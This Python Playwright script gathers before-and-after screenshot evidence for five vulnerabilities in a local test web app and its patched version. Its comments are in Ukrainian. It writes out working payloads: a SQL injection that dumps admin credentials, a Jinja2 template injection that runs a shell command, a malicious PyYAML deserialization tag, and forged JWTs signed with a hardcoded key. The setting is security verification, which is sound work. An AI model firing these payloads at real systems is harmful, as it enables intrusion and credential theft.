#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Захоплення реальних скриншотів браузера з двох живих застосунків
(baseline на :5050, виправленого на :5051) як докази ручної перевірки
вразливостей V1-V5 (замість текстових транскриптів).

Використовує справжній headless Chromium (Playwright) проти реально
запущених серверів. Для сценаріїв без власного UI (JSON API) завантажує
локальний "харнес" (harness.html) з реального диска, який виконує fetch()
із браузера напряму до цільового сервера -- тобто показана відповідь є
реальною відповіддю реального сервера, лише акуратно відображеною.
"""
import json
import os
import time
import datetime
import jwt
from playwright.sync_api import sync_playwright

BASE = "/home/claude/project/security/evidence/screenshots"
HARNESS_PATH = os.path.join(BASE, "harness.html")
BASELINE = "http://127.0.0.1:5050"
FIXED = "http://127.0.0.1:5051"

HARNESS_HTML = """<!DOCTYPE html><html><head><meta charset="utf-8"><title>harness</title>
<style>
  html,body{margin:0;padding:0;background:#1e1e1e;}
  body{color:#d4d4d4;font-family:"Consolas","Courier New",monospace;font-size:16px;padding:20px 24px;}
  .lbl{color:#6a9955;margin-top:16px;font-weight:bold;}
  .lbl:first-child{margin-top:0;}
  .req{color:#569cd6;}
  .hdr{color:#ce9178;}
  .ok{color:#4ec9b0;font-weight:bold;}
  .err{color:#f44747;font-weight:bold;}
  pre{white-space:pre-wrap;word-break:break-word;margin:6px 0 0 0;line-height:1.35;}
  .sep{border-top:1px solid #3c3c3c;margin:14px 0;}
</style></head>
<body><div id="out">...</div>
<script>
function esc(s){ return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;'); }

async function runJson(method, url, headers, bodyObj){
  const out = document.getElementById('out');
  let html = '<div class="lbl">&#36; \u0417\u0430\u043f\u0438\u0442 (Request)</div>';
  html += '<div class="req">' + esc(method) + ' ' + esc(url) + '</div>';
  const hdrs = Object.assign({'Content-Type':'application/json'}, headers||{});
  html += '<pre class="hdr">' + Object.entries(hdrs).map(([k,v])=>esc(k)+': '+esc(v)).join('\\n') + '</pre>';
  if (bodyObj) html += '<pre>' + esc(JSON.stringify(bodyObj)) + '</pre>';
  html += '<div class="sep"></div>';
  let resp, text;
  try {
    resp = await fetch(url, {method, headers: hdrs, body: bodyObj?JSON.stringify(bodyObj):undefined});
    text = await resp.text();
  } catch(e) { text = 'FETCH ERROR: ' + e; }
  html += '<div class="lbl">&#36; \u0412\u0456\u0434\u043f\u043e\u0432\u0456\u0434\u044c (Response)</div>';
  const cls = (resp && resp.ok) ? 'ok' : 'err';
  html += '<div class="' + cls + '">HTTP ' + (resp? resp.status : '???') + '</div>';
  try { text = JSON.stringify(JSON.parse(text), null, 2); } catch(e) {}
  html += '<pre>' + esc(text) + '</pre>';
  out.innerHTML = html;
  window.__done = true;
}

async function runUpload(url, headers, filename, content, mime){
  const out = document.getElementById('out');
  const fd = new FormData();
  fd.append('file', new Blob([content], {type: mime||'text/plain'}), filename);
  let html = '<div class="lbl">&#36; \u0417\u0430\u043f\u0438\u0442 (Request)</div>';
  html += '<div class="req">POST ' + esc(url) + '</div>';
  const hdrs = headers||{};
  if (Object.keys(hdrs).length) html += '<pre class="hdr">' + Object.entries(hdrs).map(([k,v])=>esc(k)+': '+esc(v)).join('\\n') + '</pre>';
  html += '<pre class="hdr">Content-Type: multipart/form-data; file=' + esc(filename) + '</pre>';
  html += '<pre>' + esc(content) + '</pre>';
  html += '<div class="sep"></div>';
  let resp, text;
  try {
    resp = await fetch(url, {method:'POST', headers: hdrs, body: fd});
    text = await resp.text();
  } catch(e) { text = 'FETCH ERROR: ' + e; }
  html += '<div class="lbl">&#36; \u0412\u0456\u0434\u043f\u043e\u0432\u0456\u0434\u044c (Response)</div>';
  const cls = (resp && resp.ok) ? 'ok' : 'err';
  html += '<div class="' + cls + '">HTTP ' + (resp? resp.status : '???') + '</div>';
  try {
    text = JSON.stringify(JSON.parse(text), null, 2);
  } catch(e) {
    if (/^\s*<!DOCTYPE html>|^\s*<html/i.test(text)) {
      const tmp = document.createElement('div');
      tmp.innerHTML = text;
      tmp.querySelectorAll('style,script,head,title').forEach(e => e.remove());
      const block = tmp.querySelector('.block1') || tmp;
      text = (block.textContent || '').replace(/[ \\t]+/g, ' ').replace(/\\n\\s*\\n+/g, '\\n').trim();
    }
  }
  html += '<pre>' + esc(text) + '</pre>';
  out.innerHTML = html;
  window.__done = true;
}

async function runRaw(method, url, headers, bodyObj){
  // Показує СИРУ відповідь сервера (вже згенеровану HTML-сторінку з
  // виконаним на сервері Jinja2-шаблоном) так, як її побачив би браузер,
  // що відкрив цю відповідь напряму.
  let resp, text;
  try {
    resp = await fetch(url, {method, headers: Object.assign({'Content-Type':'application/json'}, headers||{}),
                              body: bodyObj?JSON.stringify(bodyObj):undefined});
    text = await resp.text();
  } catch(e) { text = '<pre>FETCH ERROR: ' + e + '</pre>'; }
  document.open(); document.write(text); document.close();
  window.__done = true;
}
window.runJson = runJson;
window.runUpload = runUpload;
window.runRaw = runRaw;
</script></body></html>
"""

with open(HARNESS_PATH, "w", encoding="utf-8") as f:
    f.write(HARNESS_HTML)

HARNESS_URL = "file://" + HARNESS_PATH


def mint_token(secret, username="admin", issuer="we45", algorithm="HS256"):
    now = datetime.datetime.now(datetime.timezone.utc)
    return jwt.encode(
        {"user": username, "exp": now + datetime.timedelta(minutes=240),
         "nbf": now, "iss": issuer, "iat": now},
        secret, algorithm=algorithm,
    )


def real_login(req_ctx, base_url, username="admin", password="admin123"):
    r = req_ctx.post(f"{base_url}/login", data=json.dumps({"username": username, "password": password}),
                      headers={"Content-Type": "application/json"})
    token = r.headers.get("authorization")
    assert token, f"login did not return a token: {r.status} {r.text()}"
    return token


def shot(page, path, width=940, height=None, full_page=True):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    page.screenshot(path=path, full_page=full_page)
    print("saved", path)


def main():
    with sync_playwright() as pw:
        browser = pw.chromium.launch(
            headless=True,
            args=["--disable-web-security", "--disable-features=IsolateOrigins,site-per-process"],
        )
        context = browser.new_context(viewport={"width": 940, "height": 700})
        page = context.new_page()
        req = context.request

        # ---- реальні легітимні токени (справжній вхід у кожну систему) ----
        baseline_legit_token = real_login(req, BASELINE)
        fixed_legit_token = real_login(req, FIXED)
        forged_insecure_token = mint_token("будь-який-рядок-не-відомий-серверу", username="attacker")
        forged_hardcoded_key_token = mint_token("secret", username="admin")  # жорстко закодований ключ V5

        BEFORE = os.path.join(BASE, "before")
        AFTER = os.path.join(BASE, "after")

        # ================= BEFORE (baseline, :5050) =================

        # V1 -- SQL-ін'єкція: UNION-дамп логіна/пароля admin через /search
        page.goto(HARNESS_URL)
        page.evaluate(
            """([url, token, term]) => runJson('POST', url,
                 {'Authorization': token}, {'search': term})""",
            [f"{BASELINE}/search", baseline_legit_token,
             "nonexistent' UNION SELECT username, password, 'x' FROM user -- "],
        )
        page.wait_for_function("window.__done === true")
        shot(page, f"{BEFORE}/v1_sqli_union_dump.png")

        # V2a -- SSTI через 404-обробник (неавтентифіковано, пряма навігація)
        page.goto(f"{BASELINE}/%7B%7Bself.__init__.__globals__.__builtins__.__import__('os').popen('id').read()%7D%7D",
                   wait_until="load", timeout=15000)
        shot(page, f"{BEFORE}/v2_ssti_url_rce.png", full_page=False)

        # V2b -- SSTI через обробник винятку /search (автентифіковано):
        # SQLite повертає текст помилки, що містить необроблений фрагмент
        # запиту (включно з {{7*7}}), і цей текст іде в f-рядок шаблону
        # ПЕРЕД рендерингом -- Jinja2 обчислює вираз.
        page.goto(HARNESS_URL)
        page.evaluate(
            """([url, token]) => runRaw('POST', url,
                 {'Authorization': token},
                 {'search': "nonexistent' AND {{7*7}} --"})""",
            [f"{BASELINE}/search", baseline_legit_token],
        )
        page.wait_for_function("window.__done === true")
        shot(page, f"{BEFORE}/v2_ssti_search_error.png", full_page=False)

        # V3 -- небезпечна YAML-десеріалізація: СПРАВЖНЯ форма застосунку
        page.goto(f"{BASELINE}/yaml", wait_until="load", timeout=15000)
        malicious_yaml = (
            "!!python/object/apply:subprocess.check_output\n"
            "- [\"id\"]\n"
        )
        tmp_yaml = "/tmp/evil_rce.yaml"
        with open(tmp_yaml, "w") as f:
            f.write(malicious_yaml)
        page.set_input_files("input[type=file]", tmp_yaml)
        shot(page, f"{BEFORE}/v3_yaml_upload_form.png", full_page=False)
        page.click("input[type=submit]")
        page.wait_for_load_state("load")
        shot(page, f"{BEFORE}/v3_yaml_rce_result.png", full_page=False)

        # V4 -- обхід перевірки підпису (insecure_verify): довільний підроблений токен
        context.set_extra_http_headers({"Authorization": forged_insecure_token})
        page.goto(f"{BASELINE}/get/2", wait_until="load", timeout=15000)
        shot(page, f"{BEFORE}/v4_jwt_insecure_verify_bypass.png", full_page=False)
        context.set_extra_http_headers({})

        # V5 -- жорстко закодований ключ підпису: токен підписано ключем 'secret'
        # БЕЗ жодного реального входу в систему (пошук реального клієнта
        # з /get/2 -- "martineznorma" -- щоб показати і обхід автентифікації,
        # і фактичний доступ до даних одним запитом)
        page.goto(HARNESS_URL)
        page.evaluate(
            """([url, token]) => runJson('POST', url,
                 {'Authorization': token}, {'search': 'martineznorma'})""",
            [f"{BASELINE}/search", forged_hardcoded_key_token],
        )
        page.wait_for_function("window.__done === true")
        shot(page, f"{BEFORE}/v5_hardcoded_key_forgery.png")

        # ================= AFTER (виправлена версія, :5051) =================

        # V1 -- параметризований запит: той самий payload більше не є SQL-ін'єкцією
        page.goto(HARNESS_URL)
        page.evaluate(
            """([url, token, term]) => runJson('POST', url,
                 {'Authorization': token}, {'search': term})""",
            [f"{FIXED}/search", fixed_legit_token,
             "nonexistent' UNION SELECT username, password, 'x' FROM user -- "],
        )
        page.wait_for_function("window.__done === true")
        shot(page, f"{AFTER}/v1_sqli_blocked.png")

        # V2 -- autoescape: той самий payload у URL більше не виконується
        page.goto(f"{FIXED}/%7B%7Bself.__init__.__globals__.__builtins__.__import__('os').popen('id').read()%7D%7D",
                   wait_until="load", timeout=15000)
        shot(page, f"{AFTER}/v2_ssti_blocked.png", full_page=False)

        # V3 -- yaml.safe_load(): шкідливий тег більше не конструюється
        # (автентифіковано легітимним токеном -- показуємо, що блокує саме safe_load, а не лише автентифікація)
        page.goto(HARNESS_URL)
        page.evaluate(
            """([url, token, fname, content]) => runUpload(url, {'Authorization': token}, fname, content, 'application/x-yaml')""",
            [f"{FIXED}/yaml_hammer", fixed_legit_token, "evil_rce.yaml", malicious_yaml],
        )
        page.wait_for_function("window.__done === true")
        shot(page, f"{AFTER}/v3_yaml_blocked.png")

        # V4 -- єдина verify_jwt(): підроблений токен більше не приймається
        context.set_extra_http_headers({"Authorization": forged_insecure_token})
        page.goto(f"{FIXED}/get/2", wait_until="load", timeout=15000)
        shot(page, f"{AFTER}/v4_jwt_bypass_blocked.png", full_page=False)
        context.set_extra_http_headers({})

        # V5 -- випадковий ключ з оточення: старий жорстко закодований ключ більше не підходить
        page.goto(HARNESS_URL)
        page.evaluate(
            """([url, token]) => runJson('POST', url,
                 {'Authorization': token}, {'search': 'martineznorma'})""",
            [f"{FIXED}/search", forged_hardcoded_key_token],
        )
        page.wait_for_function("window.__done === true")
        shot(page, f"{AFTER}/v5_hardcoded_key_blocked.png")

        browser.close()


if __name__ == "__main__":
    main()
